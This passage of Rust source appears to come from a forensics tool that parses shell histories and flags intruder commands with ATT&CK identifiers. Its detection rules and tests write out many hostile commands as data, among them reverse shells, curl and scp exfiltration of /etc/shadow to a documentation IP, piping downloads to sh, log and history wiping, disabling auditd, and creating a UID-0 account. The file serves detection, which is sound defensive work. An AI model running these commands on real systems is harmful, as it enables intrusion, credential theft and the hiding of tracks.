    // the file itself, a form's part (file=@/etc/shadow), or a name in a program's text
    let hashes = |w: &str| (w.ends_with(HASHES) || w.ends_with("/etc/shadow-")) && !w.contains(' ') || python && w.contains(HASHES);
    if !ABOUT.contains(&name) && a.all().chain(from.iter().map(String::as_str)).any(hashes) {
        let away = matches!(name, "scp" | "curl" | "wget" | "nc" | "ncat" | "base64") || a.all().any(|w| TEMP.iter().any(|t| w.starts_with(t)) || w.contains(':'));
        out.push(match name {
            // beside itself before an edit, or into a backup
            "cp" | "mv" | "rsync" | "tar" | "zip" | "7z" | "dd" if !away => (Level::Review, "copies the password hashes (T1003.008)"),
            "cp" | "mv" | "rsync" | "tar" | "zip" | "7z" | "dd" | "scp" | "curl" | "wget" | "nc" | "ncat" | "base64" => (Level::Alert, "copies the password hashes (T1003.008)"),
            // who has no password, or is locked: a look at one field of it; and what an account tool changed
            "grep" | "egrep" | "awk" | "gawk" | "cut" | "sed" | "diff" | "cmp" => (Level::Review, "reads the password hashes (T1003.008)"),
            _ => (Level::Alert, "reads the password hashes (T1003.008)"),
        });
    }
    // who runs or fetches what the arguments name
    let runs = python || SHELLS.contains(&name) || matches!(name, "curl" | "wget" | "scp" | "chmod" | "tar" | "unzip" | "perl") || name == "git" && a.holds("clone");
    let low = name.to_ascii_lowercase();
    for (tool, why) in TOOLS {
        if low.contains(tool) || runs && a.all().any(|w| w.to_ascii_lowercase().contains(tool)) {
            out.push(*why);
        }
    }
    if a.all().any(|w| w.contains("stratum+")) && !matches!(name, "grep" | "egrep" | "rg") {
        out.push(MINER);
    }
    let asks = python || matches!(name, "curl" | "wget" | "http" | "https" | "nc" | "ncat" | "perl" | "ruby");
    if asks && a.all().any(|w| ["169.254.169.254", "metadata.google.internal", "[fd00:ec2::254]"].iter().any(|h| w.contains(h))) {
        out.push((Level::Review, "asks the cloud's metadata service, which hands out credentials (T1552.005)"));
    }
    if python && a.all().any(|w| w.contains("pty.spawn")) {
        out.push((Level::Alert, "turns a bare shell into a full one, as after a break-in (T1059.004)"));
    }
    if matches!(name, "echo" | "printf" | "sed" | "tee" | "perl") {
        if a.all().any(|w| w.contains("NOPASSWD")) {
            out.push((Level::Review, "allows commands as root without a password (T1548.003)"));
        }
        if a.all().any(|w| w.contains("SELINUX=disabled") || w.contains("SELINUX=permissive")) {
            out.push((Level::Review, "switches SELinux off (T1685)"));
        }
    }
    // (not the key that scp -i logs in with)
    let key = |i: usize, w: &str| ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519"].contains(&base(w)) && !i.checked_sub(1).is_some_and(|i| matches!(a.0[i].as_str(), "-i" | "--key"));
    if matches!(name, "cat" | "less" | "more" | "head" | "tail" | "base64" | "xxd" | "strings" | "scp" | "curl") && a.all().enumerate().any(|(i, w)| key(i, w)) {
        out.push((Level::Review, "shows or copies a private key (T1552.004)"));
    }
}

/// What a command line shows, the most telling sign of all. Of one that is too long to be judged whole the start and
/// the end are, and it is worth a look by itself where neither shows anything.
pub fn judge(line: &str) -> (Level, String) {
    let start = judge_part(start_of(line));
    if line.len() <= JUDGED {
        return start;
    }
    let from = (line.len() - JUDGED..line.len()).find(|i| line.is_char_boundary(*i)).unwrap_or(line.len());
    let end = judge_part(&line[from..]);
    let worst = if end.0 < start.0 { end } else { start };
    if worst.0 < Level::Info { worst } else { (Level::Review, format!("the line is {} KB long, and only its start and its end were judged, each by itself: look at the whole of it", line.len() / 1024)) }
}

/// [`judge`] for a line, or a part of one, that is judged whole.
fn judge_part(line: &str) -> (Level, String) {
    let mut own = Vec::new();
    own_signs(line, DEPTH, &mut own);
    let own = own.into_iter().map(|(l, w)| (l, w.to_string()));
    let script = crate::security::script::judge(line, true).into_iter().map(|s| (if s.sure { Level::Alert } else { Level::Review }, format!("{} (T1059.004)", s.what)));
    own.chain(script).min_by_key(|(l, _)| *l).unwrap_or((Level::Info, String::new()))
}

/// The commands of one file's text: (line, time, command). bash writes "#1700000000" over a command when
/// HISTTIMEFORMAT is set; zsh ": 1700000000:0;command", a line ending in \ going on; fish "- cmd: x" and
/// "  when: 1700000000".
pub fn parse(kind: &str, text: &str) -> Vec<(usize, i64, String)> {
    let mut out: Vec<(usize, i64, String)> = Vec::new();
    let mut at = 0;
    let mut more = false;
    for (i, l) in text.lines().enumerate() {
        match kind {
            "fish" => {
                if let Some(c) = l.strip_prefix("- cmd: ") {
                    out.push((i + 1, 0, c.replace("\\n", " ; ")));
                } else if let Some(w) = l.trim().strip_prefix("when: ")
                    && let Some(e) = out.last_mut()
                {
                    e.1 = w.trim().parse().unwrap_or(0);
                }
            }
            "zsh" => {
                let end = l.ends_with('\\');
                let body = l.trim_end_matches('\\');
                if more && let Some(e) = out.last_mut() {
                    e.2.push_str(" ; ");
                    e.2.push_str(body);
                } else if let Some((t, c)) = l.strip_prefix(": ").and_then(|r| r.split_once(';')) {
                    out.push((i + 1, t.split(':').next().and_then(|t| t.trim().parse().ok()).unwrap_or(0), c.trim_end_matches('\\').to_string()));
                } else {
                    out.push((i + 1, 0, body.to_string()));
                }
                more = end;
            }
            _ => {
                if let Some(t) = l.strip_prefix('#').and_then(|t| t.parse::<i64>().ok()).filter(|t| *t > 100_000_000) {
                    at = t;
                } else if kind == "mysql" && l == "_HiStOrY_V2_" {
                    // libedit's first line; its spaces are written \040
                } else if !l.trim().is_empty() {
                    out.push((i + 1, at, if kind == "mysql" { l.replace("\\040", " ") } else { l.to_string() }));
                    at = 0;
                }
            }
        }
    }
    out
}

/// Of one history so many bytes are read at most, its last ones, and so many lines of those.
const FILE_BYTES: u64 = 16 << 20;
const FILE_LINES: usize = 200_000;
/// All histories of one account, and of all accounts, may have so many bytes, and leave so many commands: with
/// sixteen million lines of one letter somebody without any rights could otherwise use up the machine's
/// memory as soon as root looks.
const ACCOUNT_BYTES: u64 = 32 << 20;
const ALL_BYTES: u64 = 256 << 20;
const ACCOUNT_COMMANDS: usize = 100_000;
const ALL_COMMANDS: usize = 300_000;
/// Of one command so much is kept.
const TEXT_MAX: usize = 2000;
/// How a note begins that says a history wasn't read whole.
pub(super) const ONLY: &str = "only its newest part was looked at: ";

/// One history file: its path, which shell's it is, its size, and where it stands in the list.
struct File {
    path: String,
    kind: &'static str,
    bytes: u64,
    nth: usize,
}

/// Every history of every home, and what stands out about the files themselves (missing, emptied, linked
/// away, too large to read whole): (commands, notes).
pub fn collect(root: &Root) -> (Vec<Command>, Vec<(String, Level, String)>) {
    collect_of(root, ALL_COMMANDS)
}

/// [`collect`], at most `room` commands.
fn collect_of(root: &Root, room: usize) -> (Vec<Command>, Vec<(String, Level, String)>) {
    let mut notes = Vec::new();
    let accounts = crate::sys::users::parse_passwd(&root.read_string("/etc/passwd").unwrap_or_default());
    // (those of a domain's accounts, of which there can be thousands, share what the others leave)
    let mut homes: Vec<(bool, String, Vec<File>)> = Vec::new();
    let mut nth = 0;
    let its = super::homes_of(root);
    for (home, domain) in its.all.into_iter().map(|h| (h, false)).chain(its.domains.into_iter().flat_map(|d| d.1).map(|h| (h, true))) {
        let user = accounts.iter().find(|a| a.4.trim_end_matches('/') == home.trim_end_matches('/')).map(|a| a.0.clone()).unwrap_or_else(|| home.rsplit('/').next().unwrap_or("").to_string());
        let mut files = Vec::new();
        for (f, kind) in FILES {
            let p = format!("{}/{f}", home.trim_end_matches('/'));
            let Ok(m) = std::fs::symlink_metadata(root.p(&p)) else { continue };
            if m.file_type().is_symlink() {
                let to = std::fs::read_link(root.p(&p)).map(|t| t.to_string_lossy().into_owned()).unwrap_or_default();
                notes.push((p, if to.starts_with("/dev/") { Level::Alert } else { Level::Review }, format!("the history is a link to {}: {}", sanitize(&to), if to.starts_with("/dev/") { "what is typed is thrown away (T1070.003)" } else { "it is kept somewhere else" })));
                continue;
            }
            if m.is_file() && m.len() == 0 {
                notes.push((p, Level::Review, "the history is empty: a new account, or it was cleared (T1070.003)".into()));
                continue;
            }
            nth += 1;
            files.push(File { path: p, kind, bytes: m.len(), nth });
        }
        files.sort_by_key(|f| f.bytes);
        homes.push((domain, user, files));
    }
    // the small ones first: what they leave of their share is the others'
    homes.retain(|h| !h.2.is_empty());
    homes.sort_by_key(|h| (h.0, h.2.iter().fold(0u64, |n, f| n.saturating_add(f.bytes))));
    let (mut bytes, mut room) = (ALL_BYTES, room);
    let mut out: Vec<(usize, Vec<Command>)> = Vec::new();
    let (all, local) = (homes.len(), homes.iter().filter(|h| !h.0).count());
    for (i, (domain, user, files)) in homes.iter().enumerate() {
        let several = if *domain { all - i } else { local - i };
        let (mut own_bytes, mut own_room) = ((bytes / several as u64).min(ACCOUNT_BYTES), (room / several).min(ACCOUNT_COMMANDS));
        for (k, f) in files.iter().enumerate() {
            let left = files.len() - k;
            let most = (own_bytes / left as u64).min(FILE_BYTES);
            let (mut v, part) = match read(root, user, f, most) {
                Ok(x) => x,
                Err(e) => {
                    notes.push((f.path.clone(), Level::Info, crate::util::unreadable(&f.path, &e)));
                    continue;
                }
            };
            let lost = newest(&mut v, own_room / left);
            if part.is_some() || lost > 0 {
                let of = part.unwrap_or_else(|| format!("{lost} ordinary commands before it are left out"));
                let odd = if f.bytes > 1 << 20 { ". A history that large is unusual: filler can hide what was typed before it" } else { "" };
                notes.push((f.path.clone(), Level::Review, format!("{ONLY}{of}{odd}")));
            }
            let read = f.bytes.min(most);
            (own_bytes, bytes) = (own_bytes - read, bytes - read);
            (own_room, room) = (own_room - v.len(), room - v.len());
            out.push((f.nth, v));
        }
    }
    out.sort_by_key(|o| o.0);
    (out.into_iter().flat_map(|o| o.1).collect(), notes)
}

/// The commands of one history, judged, from its last `most` bytes; and what was left out, if anything was.
fn read(root: &Root, user: &str, f: &File, most: u64) -> std::io::Result<(Vec<Command>, Option<String>)> {
    let (b, before) = super::timeline::end_of(root, &f.path, most)?;
    let text = String::from_utf8_lossy(&b);
    // the first line of a part is torn
    let start = if before > 0 { text.find('\n').map_or(text.len(), |i| i + 1) } else { 0 };
    let first = text.rmatch_indices('\n').nth(FILE_LINES).map_or(start, |(i, _)| start.max(i + 1));
    let skipped = text[..first].matches('\n').count();
    // SQL and Python are other languages: only a shell's commands are judged
    let shell = matches!(f.kind, "bash" | "zsh" | "fish" | "ash" | "ksh");
    let v = parse(f.kind, &text[first..])
        .into_iter()
        .map(|(line, at, c)| {
            let (level, why) = if shell { judge(&c) } else { (Level::Info, String::new()) };
            let c = start_of(&c);
            let text = if matches!(f.kind, "mysql" | "psql" | "redis") { sql_without_secrets(c) } else { crate::report::process::typed_without_secrets(f.kind, &sanitize(c)) };
            Command { user: user.to_string(), file: f.path.clone(), line: if before > 0 { 0 } else { line + skipped }, at, text: crate::util::ellipsize(&text, TEXT_MAX), level, why }
        })
        .collect();
    let part = if before > 0 {
        Some(format!("the last {} of {}", crate::util::fmt_bytes(most), crate::util::fmt_bytes(f.bytes)))
    } else {
        (first > start).then(|| format!("its last {FILE_LINES} lines"))
    };
    Ok((v, part))
}

/// Leave out the oldest of `v` until no more than `most` are left, the ordinary ones before those that stand out;
/// how many went.
fn newest(v: &mut Vec<Command>, most: usize) -> usize {
    let over = v.len().saturating_sub(most);
    let mut more = over;
    v.retain(|c| {
        let goes = more > 0 && c.level == Level::Info;
        more -= usize::from(goes);
        !goes
    });
    v.drain(..more);
    // (a vector keeps the room of what it lost)
    v.shrink_to_fit();
    over
}

/// A database console's line without the passwords such lines hold: from IDENTIFIED BY 'x', PASSWORD 'x' or
/// AUTH x on, whichever comes first.
pub(super) fn sql_without_secrets(l: &str) -> String {
    let l = sanitize(l);
    // upper-casing ASCII keeps every byte in its place
    let up = l.to_ascii_uppercase();
    match ["IDENTIFIED BY", "PASSWORD", "AUTH ", "REQUIREPASS", "MASTERAUTH"].iter().filter_map(|k| up.find(k).map(|i| i + k.len())).min() {
        Some(end) => format!("{} (left out)", l[..end].trim_end()),
        None => l,
    }
}

/// The events of the commands whose time is known, for the time line.
pub fn events(cmds: &[Command], from: i64, to: i64) -> Vec<super::timeline::Event> {
    use super::timeline::{Event, Source};
    cmds.iter().filter(|c| c.at >= from && c.at <= to && c.at > 0).map(|c| Event::new(c.at, Source::Command, &c.user, format!("typed: {}", crate::util::ellipsize(&c.text, 240)), &c.file).flag(c.level, &c.why)).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    /// However many homes a Windows domain has, the commands of the accounts here are read as if there were none.
    #[test]
    fn homes_of_a_domain_share_what_is_left() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-hist-domain-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |h: &str, n: usize| {
            std::fs::create_dir_all(root.p(h)).unwrap();
            std::fs::write(root.p(&format!("{h}/.bash_history")), "ls\n".repeat(n)).unwrap();
        };
        put("/root", 60);
        (0..30).for_each(|i| put(&format!("/home/CORP/u{i}"), 20));
        std::fs::set_permissions(root.p("/home/CORP"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        let (v, notes) = collect_of(&root, 100);
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(v.iter().filter(|c| c.user == "root").count(), 60);
        assert!(v.len() == 100 && v.iter().any(|c| c.user == "u29") && notes.iter().all(|n| n.0.starts_with("/home/CORP/")), "{} {notes:?}", v.len());
    }

    #[test]
    fn histories_as_each_shell_writes_them() {
        assert_eq!(parse("bash", "ls\n#1700000000\ncd /tmp\n\nid\n"), [(1, 0, "ls".to_string()), (3, 1_700_000_000, "cd /tmp".into()), (5, 0, "id".into())]);
        assert_eq!(parse("bash", "# a comment\n#12\n").len(), 2, "only a time is a time");
        assert_eq!(parse("zsh", ": 1700000000:5;echo a\\\nb\nls\n"), [(1, 1_700_000_000, "echo a ; b".to_string()), (3, 0, "ls".into())]);
        assert_eq!(parse("fish", "- cmd: git log\n  when: 1700000000\n  paths:\n    - x\n- cmd: ls\n"), [(1, 1_700_000_000, "git log".to_string()), (5, 0, "ls".into())]);
        assert_eq!(parse("mysql", "_HiStOrY_V2_\nshow\\040tables;\n"), [(2, 0, "show tables;".to_string())]);
        for k in ["bash", "zsh", "fish", "mysql"] {
            for t in ["", "\\", ": ", ": ;", "#", "- cmd: ", "  when: x", "\n\n"] {
                parse(k, t);
            }
        }
    }

    #[test]
    fn what_intruders_type_and_what_everybody_types() {
        for (c, l, t) in [
            ("history -c", Level::Alert, "T1070.003"),
            ("cd /tmp; rm -rf ~/.bash_history", Level::Alert, "T1070.003"),
            ("cat /etc/shadow", Level::Alert, "T1003.008"),
            ("nc 203.0.113.9 4444 -e /bin/sh", Level::Alert, "T1059.004"),
            ("find / -perm -4000 -type f 2>/dev/null", Level::Review, "T1548.001"),
            ("echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys", Level::Review, "T1098.004"),
            ("bash -i >& /dev/tcp/203.0.113.9/443 0>&1", Level::Alert, "T1059.004"),
            ("touch -r /bin/ls /usr/bin/x", Level::Review, "T1070.006"),
        ] {
            let (lv, why) = judge(c);
            assert!(lv == l && why.contains(t), "{c}: {lv:?} {why}");
        }
        for c in ["ls -la", "vim /etc/nginx/nginx.conf", "sudo apt update", "git commit -m 'remove history -x'", "systemctl restart nginx", "cat /etc/passwd", "grep -r password /var/log/syslog", "touch newfile", "firm -x", "ssh -p 22 host", "docker run -v /srv:/data img"] {
            assert_eq!(judge(c), (Level::Info, String::new()), "{c}");
        }
        // behind more filler than is judged of one line, and with nothing but filler
        let long = "é".repeat(JUDGED / 2 + 5);
        for (c, l, t) in [
            (format!(": {long} ; curl http://203.0.113.9/a.sh | sh"), Level::Alert, "T1059.004"),
            (format!("cat /etc/shadow ; : {long}"), Level::Alert, "T1003.008"),
            (format!("echo {long} | base64 -d | bash"), Level::Review, "decodes base64"),
            (format!(": {long} ; history -c ; : {long}"), Level::Review, "KB long, and only its start and its end were judged"),
        ] {
            let (lv, why) = judge(&c);
            assert!(lv == l && why.contains(t), "{}: {lv:?} {why}", c.replace(&long, "…"));
        }
    }

    /// Ordinary administration raises nothing, not even for a look: package work, git, containers, automation,
    /// backups, searches, downloads of files, SSH, services, configuration, databases.
    #[test]
    fn ordinary_administration_stays_quiet() {
        let quiet = r##"
apt update && apt -y full-upgrade
sudo apt install nmap netcat-openbsd tcpdump
dnf -y install john chisel
sudo dnf history info 12
rpm -qa --last | head
pacman -Syu --noconfirm
dpkg -l | grep -i nginx
snap refresh
pip install --user -r requirements.txt
git add -A && git commit -m "remove history -c and rm ~/.bash_history from the docs"
git log --oneline --graph -20
git push origin main
git clone https://github.com/torvalds/linux.git
docker ps -a
docker run --rm -it -v /srv/www:/usr/share/nginx/html:ro -p 8080:80 nginx
docker run -v "$PWD":/work -w /work node:20 npm ci
docker compose up -d --build
docker exec -it web bash -c 'nginx -t'
podman run -d --name db -e POSTGRES_PASSWORD=x -v pgdata:/var/lib/postgresql/data postgres:16
sudo usermod -aG docker $USER
sudo usermod -s /bin/zsh alice
sudo usermod -L bob
sudo gpasswd -d eve wheel
sudo usermod -rG wheel eve
usermod -r -G sudo eve
usermod --remove --groups wheel eve
kubectl get pods -A -o wide
kubectl exec -it web-0 -- sh
kubectl logs -f deploy/api --since=1h
kubectl apply -f k8s/ && kubectl rollout status deploy/api
helm upgrade --install web ./chart -f values.yaml
ansible-playbook -i hosts site.yml --limit web -e version=1.2
ansible all -m ping
./backup.sh >> /var/log/backup.log 2>&1
/usr/local/bin/backup > /var/log/backup.log 2>&1
rsync -a --delete /srv/ backup@10.0.0.2:/backup/srv/
restic -r /mnt/backup backup /etc /home --exclude-caches
tar czf /backup/etc-$(date +%F).tar.gz /etc
tar -xzf linux-6.12.tar.gz -C /usr/src
mysqldump --all-databases | gzip > /backup/db.sql.gz
rm price_history.csv
rm -rf node_modules build/ dist/
rm -f /etc/nginx/sites-enabled/default
find . -name '*.pyc' -delete
find /var/www -type f -name '*.php' -mtime -1
find /srv -perm 0644 -newer /tmp/ref -print
find /home -name id_rsa.pub
find /etc/ssl -name '*.pem' -exec openssl x509 -noout -enddate -in {} \;
grep -rn "password" /etc/postfix
grep -c 'Failed password' /var/log/auth.log
tail -f /var/log/syslog | grep --line-buffered -e error
journalctl -u nginx --since "1 hour ago" --no-pager
journalctl -xeu ssh.service
curl -fsSLO https://nginx.org/download/nginx-1.26.2.tar.gz
curl -s https://api.github.com/repos/restic/restic/releases/latest | jq -r .tag_name
curl -I http://localhost:8080/health
wget -qO- https://example.org/checksums.txt | sha256sum -c -
echo -e "stats\nquit" | nc localhost 11211
nc -zv db1 5432
sed -e 's/a/b/' conf | nc host 1
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.0.0.5:80
ssh -p 2222 -i ~/.ssh/id_ed25519 deploy@web01 'ls -R /srv/releases'
ssh -L 5432:localhost:5432 db1
scp -i ~/.ssh/id_rsa dump.sql db1:/tmp/
ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519
ssh-copy-id alice@10.0.0.7
vim ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys && chmod 700 ~/.ssh
systemctl restart nginx php8.3-fpm
systemctl status auditd
sudo pkill -HUP auditd
pkill -USR1 auditd
pkill --signal SIGUSR2 auditd
pkill -USR1 rsyslogd
systemctl kill -s USR2 systemd-journald
pkill -HUP firewalld
pkill -hup -x auditd
pkill -0 auditd
killall -s HUP rsyslogd
killall -1 rsyslogd
systemctl kill -s HUP rsyslog.service
systemctl kill --signal=HUP auditd
sudo service auditd restart
systemctl enable --now firewalld
systemctl disable --now apache2
systemctl list-units --failed
ufw allow 443/tcp
iptables -L -n -v
iptables -A INPUT -p tcp --dport 443 -j ACCEPT
nft list ruleset
firewall-cmd --reload
sudo vim /etc/ssh/sshd_config
sudo sed -i 's/^#PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config
sudo tee /etc/sysctl.d/99-local.conf <<< 'vm.swappiness = 10'
echo 'export PATH=$PATH:/opt/bin' >> ~/.bashrc
export HISTSIZE=100000 HISTFILESIZE=200000 HISTCONTROL=ignoreboth
HISTSIZE=05
visudo -c
ls -l /etc/shadow /etc/ld.so.preload
chmod 640 /etc/shadow && chown root:shadow /etc/shadow
auditctl -w /etc/shadow -p wa -k identity
chmod 755 /usr/local/bin/backup
chmod -R g+s /srv/shared
chmod 2775 /srv/shared && chmod 1777 /srv/tmp
chattr -V file
touch /etc/cloud/cloud-init.disabled
setcap cap_net_bind_service=+ep /usr/bin/node
getcap /usr/bin/ping
nsenter -t 12345 -n ip addr
psql -U postgres -c 'select count(*) from pg_stat_activity'
mysql -e "show processlist"
redis-cli info memory
pg_dump app | ssh db2 'psql app'
dd if=/dev/sda of=/backup/disk.img bs=4M status=progress
truncate -s 10G /srv/vm/disk.img
wipefs /dev/sdb
lsblk -f; df -h; free -m
crontab -l
man nmap; which nmap; command -v ncat
nmap --version
cloudflared tunnel list
ps aux | grep xmrig
pkill -f gunicorn
kill -9 12345
su - postgres -c 'pg_ctl reload'
watch -n 2 'ls -la /var/spool/exim4/input | wc -l'
for h in web1 web2; do ssh $h uptime; done
"##;
        let lines: Vec<&str> = quiet.lines().filter(|l| !l.is_empty()).collect();
        assert!(lines.len() >= 100, "{}", lines.len());
        let loud: Vec<String> = lines.iter().map(|c| (c, judge(c))).filter(|(_, (l, _))| *l != Level::Info).map(|(c, (l, w))| format!("{c}\n    {l:?} {w}")).collect();
        assert!(loud.is_empty(), "\n{}", loud.join("\n"));
    }

    /// What a rule says it finds is found in its usual spellings, and what is said of it is true.
    #[test]
    fn what_a_rule_is_for_is_found_as_people_write_it() {
        use Level::{Alert, Review};
        let found: &[(Level, &str, &[&str])] = &[
            (Alert, "clears the shell history", &["history -c", "history -cw", "history -w && history -c", "sudo -u al bash -c 'history -c'"]),
            (Review, "deletes a line of the shell history", &["history -d 512"]),
            (Alert, "stops the shell from keeping a history", &["unset HISTFILE", "unset HISTFILE HISTSIZE", "export HISTSIZE=0", "export HISTFILESIZE=0", "HISTSIZE=0 bash", "set +o history", "shopt -uo history", "SAVEHIST=0", "export HISTIGNORE='*'"]),
            (Alert, "throws the shell history away", &["export HISTFILE=/dev/null", "HISTFILE=", "HISTFILE='' ; ls"]),
            (Alert, "deletes a history file", &["rm ~/.bash_history", "cd /tmp; rm -rf ~/.bash_history", "\\rm -f /root/.zsh_history", "shred -u ~/.bash_history", "rm -f \"$HISTFILE\"", "rm ~/.*_history", "find /home -name .bash_history -delete"]),
            (Alert, "empties, overwrites or links away a history file", &["ln -sf /dev/null ~/.bash_history", "> ~/.bash_history", ">~/.bash_history", "cat /dev/null > /root/.bash_history", "cp /dev/null ~/.bash_history", "truncate -s 0 ~/.mysql_history", ": > ~/.local/share/fish/fish_history"]),
            (Review, "edits a history file", &["sed -i '/curl/d' ~/.bash_history", "vim ~/.bash_history"]),
            (Review, "ends the shell before it writes its history", &["kill -9 $$", "kill -KILL $BASHPID"]),
            (Review, "deletes logs", &["rm -rf /var/log/nginx/*", "sudo rm /var/log/auth.log", "find /var/log -type f -name '*.gz' -delete", "find /var/log -name '*.1' -exec rm -f {} \\;"]),
            (Alert, "destroys logs", &["shred -zu /var/log/auth.log"]),
            (Review, "empties or overwrites a log", &[">/var/log/wtmp", "> /var/log/btmp", "echo '' > /var/log/secure", "cat /dev/null >| /var/log/nginx/access.log", "sudo truncate -s0 /var/log/syslog", "sudo sh -c '> /var/log/lastlog'", "cp /dev/null /var/log/wtmp", "echo | sudo tee /var/log/messages", "utmpdump -r < /tmp/w > /var/log/wtmp"]),
            (Alert, "takes lines out of a log", &["sed -i '/203.0.113.9/d' /var/log/auth.log"]),
            (Review, "gives a file another one's dates", &["touch -r /bin/ls /usr/bin/x", "touch -acmr /bin/ls /tmp/x", "touch --reference=/bin/ls x"]),
            (Review, "sets a file's date by hand", &["touch -t 202001010000 /usr/bin/x", "touch -d '2020-01-01' x", "touch --date='2 years ago' x"]),
            (Review, "empties the journal", &["journalctl --rotate; journalctl --vacuum-time=1s", "journalctl --vacuum-size=1K"]),
            (Review, "switches SELinux to permissive", &["setenforce 0", "sudo setenforce Permissive"]),
            (Review, "switches SELinux off", &["sed -i 's/SELINUX=enforcing/SELINUX=disabled/' /etc/selinux/config"]),
            (Alert, "stops the audit log", &["service auditd stop", "systemctl stop auditd", "systemctl mask auditd.service", "sudo systemctl disable --now auditd", "/etc/init.d/auditd stop", "pkill auditd", "pkill -9 auditd", "pkill -ABRT auditd", "pkill -s 1 auditd", "killall -s KILL auditd", "systemctl kill auditd", "systemctl kill -s SIGSEGV auditd.service", "systemctl stop auditd --signal=HUP"]),
            (Alert, "switches auditing off", &["auditctl -e 0", "auditctl -e0"]),
            (Alert, "deletes the audit rules", &["auditctl -D"]),
            (Review, "stops the system's log", &["systemctl stop rsyslog", "service rsyslog stop", "pkill -USR2 rsyslogd", "killall -s 12 syslog-ng", "systemctl kill -s HUP systemd-journald"]),
            (Review, "switches AppArmor off", &["systemctl disable --now apparmor", "aa-teardown"]),
            (Review, "empties the firewall or a part of it", &["iptables -F", "iptables --flush", "ip6tables -t nat -F", "nft flush ruleset"]),
            (Review, "switches the firewall off", &["ufw disable", "ufw --force reset", "systemctl stop firewalld", "systemctl disable --now ufw", "systemctl mask nftables", "service iptables stop", "pkill -USR1 firewalld", "pkill -10 firewalld", "killall --signal SIGUSR2 firewalld", "systemctl kill -s USR1 auditd firewalld.service"]),
            (Review, "lets in what no firewall rule forbids", &["iptables -P INPUT ACCEPT"]),
            (Review, "makes a file unchangeable", &["chattr +i /etc/resolv.conf", "chattr -R +ia /usr/local/x"]),
            (Review, "makes a protected file changeable", &["chattr -i /etc/passwd", "chattr -ia /etc/cron.d/x"]),
            (Review, "changes which keys may log in", &["echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys", "echo ssh-ed25519 AAAA>>~/.ssh/authorized_keys", "cat k.pub | sudo tee -a /home/al/.ssh/authorized_keys", "curl -s -o /root/.ssh/authorized_keys http://203.0.113.9/k"]),
            (Alert, "writes the file that loads a library into every program", &["echo /usr/lib/x.so > /etc/ld.so.preload", "echo /usr/lib/x.so | tee -a /etc/ld.so.preload"]),
            (Review, "loads a library from a temporary directory", &["LD_PRELOAD=/tmp/x.so /usr/bin/id"]),
            (Review, "makes a program run with its owner's rights", &["chmod 4755 /usr/local/bin/x", "chmod u+s /bin/bash", "chmod +s x", "chmod 06755 x", "chmod ug+xs x", "cp /bin/bash /var/x && chmod 4777 /var/x", "install -o root -m 4755 x /usr/local/bin/x"]),
            (Review, "gives a program a part of root's rights", &["setcap cap_setuid+ep /usr/bin/python3.12"]),
            (Review, "makes an account", &["useradd eve", "adduser eve", "adduser --disabled-password --gecos '' eve", "useradd -r -s /usr/sbin/nologin svc"]),
            (Review, "makes somebody an administrator", &["usermod -aG sudo eve", "sudo usermod -a -G adm,wheel eve", "usermod --append --groups sudo eve", "usermod -aGwheel,docker,render eve", "usermod -s /bin/bash -d/srv/r -G wheel eve", "gpasswd -a eve wheel", "adduser eve sudo", "useradd -m -G wheel eve", "groupmems -g wheel -a eve"]),
            (Alert, "root's UID 0", &["useradd -o -u 0 -g 0 toor", "usermod -o -u 0 eve"]),
            (Alert, "writes into the lists of accounts by hand", &["echo 'x:x:0:0::/root:/bin/bash' >> /etc/passwd"]),
            (Review, "lets an account in without a password", &["passwd -d root"]),
            (Review, "without a password (T1548.003)", &["echo 'eve ALL=(ALL) NOPASSWD: ALL' > eve"]),
            (Review, "changes who may become root", &["cp eve /etc/sudoers.d/eve"]),
            (Review, "adds a scheduled job", &["echo '* * * * * root /usr/local/x' > /etc/cron.d/x"]),
            (Review, "replaces an account's scheduled jobs", &["(crontab -l; echo '@reboot /usr/local/x') | crontab -"]),
            (Review, "loads a kernel module from a file", &["insmod ./x.ko"]),
            (Alert, "reads the password hashes", &["cat /etc/shadow", "less /etc/shadow", "sudo tail -n 3 /etc/shadow", "strings < /etc/shadow", "echo \"$(cat /etc/shadow)\"", "python3 -c \"print(open('/etc/shadow').read())\""]),
            (Review, "reads the password hashes", &["getent shadow", "grep root /etc/shadow", "diff /etc/shadow /etc/shadow-"]),
            (Alert, "copies the password hashes", &["cp /etc/shadow /tmp/.s", "scp /etc/shadow al@203.0.113.9:", "base64 /etc/shadow", "curl -F f=@/etc/shadow http://203.0.113.9/"]),
            (Review, "copies the password hashes", &["cp -p /etc/shadow /etc/shadow.bak"]),
            (Alert, "for cracking", &["unshadow passwd shadow > h"]),
            (Alert, "cracks password hashes", &["john --wordlist=rockyou.txt h", "hashcat -m 1800 h rockyou.txt"]),
            (Alert, "searches for ways to become root", &["./linpeas.sh -a", "curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o l", "bash LinEnum.sh"]),
            (Review, "watches other accounts' processes", &["./pspy64"]),
            (Alert, "reads passwords from memory", &["python3 mimipenguin.py"]),
            (Review, "looks for programs that run as their owner", &["find / -perm -4000 -type f 2>/dev/null", "find / -perm -u=s -type f", "find / -perm /6000", "find / -perm -u+s"]),
            (Alert, "looks for private keys", &["find / -name id_rsa", "find /home -name 'id_*' 2>/dev/null", "grep -rl 'PRIVATE KEY' /home /root"]),
            (Review, "shows or copies a private key", &["cat ~/.ssh/id_rsa", "scp /root/.ssh/id_ed25519 al@203.0.113.9:"]),
            (Review, "looks for programs with special rights", &["getcap -r / 2>/dev/null"]),
            (Review, "asks the cloud's metadata service", &["curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"]),
            (Alert, "gives a shell to a network connection", &["nc 203.0.113.9 4444 -e /bin/sh", "nc -e /bin/sh 203.0.113.9 4444", "ncat --exec /bin/bash 203.0.113.9 443", "nc.traditional -nlvp 4444 -c sh", "/bin/busybox nc 203.0.113.9 1 -e sh"]),
